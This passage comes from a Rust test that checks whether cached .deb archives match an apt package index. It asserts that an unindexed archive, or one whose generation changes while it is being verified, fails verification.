    fx.file("var/cache/apt/archives/other.deb", b"not in any index");
    fx.file("var/cache/apt/archives/tool.deb", b"archive bytes");
    let apt = pkgdb::load_apt_index(&fx.root, &|_| false);
    let verify = |rel: &str, gens: &[u64]| {
        let source = ScriptedGen::new(gens);
        let file = fx.open(rel);
        let path = Path::new("/").join(rel);
        let result = pkgdb::verify_archive(&fx.store, &fx.table, &apt, &*source, &file, &path, false).unwrap();
        (result.is_ok(), source.released())
    };
    assert_eq!(verify("var/cache/apt/archives/other.deb", &[7]), (false, 1));
    assert_eq!(verify("var/cache/apt/archives/tool.deb", &[7, 8]), (false, 1));
    assert_eq!(verify("var/cache/apt/archives/tool.deb", &[7]), (true, 0));
}
